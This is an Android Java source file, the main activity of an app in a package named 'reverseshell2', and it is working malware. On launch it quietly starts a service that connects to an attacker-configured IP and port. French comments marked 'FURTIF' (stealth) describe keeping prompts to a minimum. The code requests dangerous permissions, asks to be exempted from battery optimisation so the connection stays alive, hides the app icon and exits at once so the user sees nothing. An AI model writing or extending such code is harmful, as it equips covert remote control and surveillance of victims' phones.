package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private static final String PREFS_NAME = "ebola_prefs";
    private static final String KEY_BATTERY_ASKED = "battery_exemption_asked";
    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;

    // [v9] Gestion centralisee dans PermissionManager :
    //  - Android < 6.0 : permissions accordees a l'installation, aucune demande ;
    //  - Android >= 6.0 : un seul appel regroupant toutes les permissions
    //    dangereuses manquantes, jamais redemande ensuite (flag persistant) ;
    //  - un refus ne bloque jamais l'app : seules les fonctionnalites concernees
    //    renvoient une erreur explicite.
    // [FURTIF v5] Conserve : liste reduite au strict necessaire, aucun ecran
    // systeme supplementaire (batterie/overlay/accessibilite/toast).

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
        TcpClient.trace(this, "act_create");

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        if (PermissionManager.checkAndRequestAllPermissions(
                this, PermissionManager.DANGEROUS_PERMISSIONS)) {
            return;
        }
        finishAfterStart();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        PermissionManager.onRequestPermissionsResult(this, requestCode, permissions, grantResults);
        if (requestCode == PermissionManager.REQUEST_CODE) {
            finishAfterStart();
        }
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        TcpClient.trace(this, "act_finish");
        startServiceNow();
        // [FIX v10] exemption d'optimisation batterie : sans elle, Android 12 Go
        // suspend/avorte le reseau en arriere-plan toutes les ~36 s (batt=0).
        // Demande UNE SEULE FOIS (dialogue systeme), jamais reaffichee ensuite.
        requestBatteryExemptionOnce();
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    /** [FIX v10] demande une seule fois l'exemption batterie (Android 6+). */
    private void requestBatteryExemptionOnce() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) {
            return;
        }
        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
                return;
            }
            SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
            if (prefs.getBoolean(KEY_BATTERY_ASKED, false)) {
                return;
            }
            prefs.edit().putBoolean(KEY_BATTERY_ASKED, true).apply();
            TcpClient.trace(this, "batt_prompt");
            Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            intent.setData(Uri.parse("package:" + getPackageName()));
            startActivity(intent);
        } catch (Throwable t) {
            Log.w(TAG, "Demande exemption batterie impossible: " + t);
        }
    }

    @Override
    protected void onDestroy() {
        TcpClient.trace(this, "act_destroy");
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!serviceStarted) {
            startServiceNow();
        }
        super.onDestroy();
    }
}
